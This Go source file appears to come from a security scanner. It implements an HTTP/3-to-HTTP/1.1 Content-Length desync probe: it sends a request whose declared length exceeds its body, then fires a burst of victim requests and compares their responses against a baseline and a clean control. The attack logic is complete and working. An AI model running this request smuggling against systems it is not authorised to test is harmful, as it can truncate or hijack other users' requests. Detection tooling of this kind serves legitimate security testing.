package probe

import (
	"context"
	"errors"
	"fmt"
	"net"
	"time"

	quic "github.com/bogdanfinn/quic-go-utls"
)

// H3CLProbe targets the classic H3.CL translation desync: a front-end forwards
// a Content-Length larger than the DATA frame to a keep-alive HTTP/1.1 origin,
// then forwards the next request (the victim) on the same upstream socket. The
// origin consumes the victim's request line as the tail of the candidate body,
// so the victim is truncated or answered with 400/404 instead of its baseline.
//
// The canary is intentionally not the detector here. The detector is the
// victim's own response deviating from a baseline victim measured on the same
// connection, with a clean-candidate control to reject an unstable target.
type H3CLProbe struct {
	Path           string
	Timeout        time.Duration
	Insecure       bool
	DeclaredLength int64
	// VictimBurst sends several valid victim streams immediately after the
	// candidate. A front-end with an upstream pool does not guarantee that one
	// victim lands on the same TCP socket as the candidate; the burst raises
	// the chance that at least one does.
	VictimBurst int
}

func (p *H3CLProbe) Name() string { return "h3-cl" }

const h3CLVictimNonce = "omni-h3-cl-victim"

func (p *H3CLProbe) ExecutePacket(ctx context.Context, target Target, dialer H3PacketDialer) (*Result, error) {
	if p == nil {
		return nil, errors.New("probe: nil h3-cl probe")
	}
	if target.Addr == "" {
		return nil, errors.New("probe: target address is required")
	}
	if dialer == nil {
		return nil, errors.New("probe: h3-cl probe needs a packet dialer")
	}
	addr, err := net.ResolveUDPAddr("udp", target.Addr)
	if err != nil {
		return nil, fmt.Errorf("probe: h3-cl target address: %w", err)
	}
	timeout := p.Timeout
	if timeout <= 0 {
		timeout = h3DefaultTimeout
	}
	declared := p.DeclaredLength
	if declared <= 0 {
		declared = 64
	}
	path := p.Path
	if path == "" {
		path = target.RequestPath()
	}
	authority := target.HostHeader()

	res := newResult(p.Name(), target, nil)
	started := time.Now()
	defer func() { res.Duration = time.Since(started) }()

	pc, err := dialer.ListenPacket(ctx, "udp", target.Addr)
	if err != nil {
		return nil, err
	}
	defer pc.Close()
	tr, err := DialH3(ctx, pc, addr, authority, p.Insecure)
	if err != nil {
		return res, fmt.Errorf("probe: h3-cl baseline unavailable: %w", err)
	}
	defer tr.Close()

	victimReq := H3Request{
		Method:    "GET",
		Authority: authority,
		Path:      path,
		Headers: []H3Header{
			{Name: "user-agent", Value: "omnislash-probe/1"},
			{Name: "accept", Value: "*/*"},
			{Name: "x-omni-h3-victim", Value: h3CLVictimNonce},
		},
	}
	baseline, err := tr.Do(ctx, victimReq, timeout)
	if err != nil || baseline.Status == 0 {
		return res, fmt.Errorf("probe: h3-cl baseline unavailable: %w", err)
	}
	res.Responses = append(res.Responses, h3ResponseRecord(1, baseline))

	// Control: a clean candidate must leave the victim identical to baseline.
	cleanCandidate := H3Request{
		Method:    "GET",
		Authority: authority,
		Path:      path,
		Headers:   []H3Header{{Name: "user-agent", Value: "omnislash-probe/1"}},
	}
	if _, err := tr.Do(ctx, cleanCandidate, timeout); err != nil {
		res.Findings = append(res.Findings, Finding{
			Kind: "h3_control_unstable", Confidence: ConfidenceLow,
			Detail: fmt.Sprintf("clean candidate failed: %v", err),
		})
		return res, nil
	}
	controlVictim, err := tr.Do(ctx, victimReq, timeout)
	if err != nil || !sameH3Response(baseline, controlVictim) {
		res.Findings = append(res.Findings, Finding{
			Kind: "h3_control_unstable", Confidence: ConfidenceLow,
			Detail: fmt.Sprintf("clean candidate changed the victim (err=%v); refusing to claim a desync", err),
		})
		return res, nil
	}

	// Attack: CL larger than the DATA frame. Keep the candidate stream open so
	// the translator forwards a partial body and waits for the rest.
	candidate := H3Request{
		Method:    "GET",
		Authority: authority,
		Path:      path,
		Headers: []H3Header{
			{Name: "user-agent", Value: "omnislash-probe/1"},
			{Name: "content-length", Value: fmt.Sprintf("%d", declared)},
		},
		Body: []byte("short"),
	}
	candStream, err := tr.StartRequest(ctx, candidate, timeout, false)
	if err != nil {
		return res, fmt.Errorf("probe: h3-cl candidate unavailable: %w", err)
	}
	// Give the translator a moment to forward the candidate headers and the
	// short DATA frame before the victim streams arrive. Reading the candidate
	// response here would deadlock: the vulnerable upstream is still waiting
	// for the rest of the declared body.
	time.Sleep(25 * time.Millisecond)

	burst := p.VictimBurst
	if burst <= 0 {
		burst = 4
	}
	victimStreams := make([]*quic.Stream, 0, burst)
	for i := 0; i < burst; i++ {
		stream, err := tr.StartRequest(ctx, victimReq, timeout, true)
		if err != nil {
			break
		}
		victimStreams = append(victimStreams, stream)
	}
	victims := make([]*H3Response, 0, len(victimStreams))
	victimErrs := make([]error, 0, len(victimStreams))
	for _, stream := range victimStreams {
		v, err := tr.ReadResponse(ctx, stream, timeout)
		victims = append(victims, v)
		victimErrs = append(victimErrs, err)
		if v != nil {
			res.Responses = append(res.Responses, h3ResponseRecord(len(res.Responses)+1, v))
		}
	}
	// The vulnerable upstream now answers the candidate after consuming the
	// victim prefix; the response may be a 200 with the glued body or a 400.
	candResp, candErr := tr.ReadResponse(ctx, candStream, timeout)
	_ = candStream.Close()
	if candResp != nil {
		res.Responses = append(res.Responses, h3ResponseRecord(len(res.Responses)+1, candResp))
	}

	res.Payloads = append(res.Payloads,
		fmt.Sprintf("baseline_victim status=%d body=%q", baseline.Status, string(baseline.Body)),
		fmt.Sprintf("attack_candidate declared_cl=%d data_bytes=%d status=%d error=%v", declared, len(candidate.Body), statusOf(candResp), candErr),
	)
	for i, v := range victims {
		res.Payloads = append(res.Payloads,
			fmt.Sprintf("attack_victim[%d] status=%d body=%q error=%v", i, statusOf(v), h3BodyString(v), victimErrs[i]))
	}

	// Confirmed desync: at least one valid victim no longer looks like its
	// baseline. A connection error alone is not enough (the front-end may have
	// torn the whole connection down); require an actual response.
	for i, victim := range victims {
		if victim != nil && (victim.Status != baseline.Status || string(victim.Body) != string(baseline.Body)) {
			res.Findings = append(res.Findings, Finding{
				Kind: "h3_cl_desync", Confidence: ConfidenceHigh, Score: 1,
				Detail: fmt.Sprintf("victim[%d] changed after a CL=%d/DATA=%d candidate: status %d->%d, body %q->%q",
					i, declared, len(candidate.Body), baseline.Status, victim.Status, string(baseline.Body), string(victim.Body)),
			})
			res.Mutation = "h3-cl"
			res.RawPair = &RawPair{
				Clean:    renderH3ForDump(cleanCandidate),
				Mutated:  renderH3ForDump(candidate),
				Mutation: "h3-cl",
			}
			return res, nil
		}
	}
	for i, victim := range victims {
		if victim != nil && (h3BodyOrHeadersContain(candResp, h3CLVictimNonce) || h3BodyOrHeadersContain(candResp, string(baseline.Body))) {
			res.Findings = append(res.Findings, Finding{
				Kind: "h3_cl_response_shift", Confidence: ConfidenceHigh, Score: 1,
				Detail: fmt.Sprintf("candidate response carried victim[%d] body/nonce; upstream responses were shifted", i),
			})
			res.Mutation = "h3-cl"
			return res, nil
		}
	}
	for i, err := range victimErrs {
		if err != nil && victims[i] == nil {
			res.Findings = append(res.Findings, Finding{
				Kind: "h3_cl_victim_lost", Confidence: ConfidenceMedium,
				Detail: fmt.Sprintf("victim[%d] produced no response after the candidate: %v", i, err),
			})
			break
		}
	}
	return res, nil
}

func sameH3Response(a, b *H3Response) bool {
	if a == nil || b == nil {
		return a == b
	}
	return a.Status == b.Status && string(a.Body) == string(b.Body)
}

func h3BodyString(r *H3Response) string {
	if r == nil {
		return ""
	}
	return string(r.Body)
}
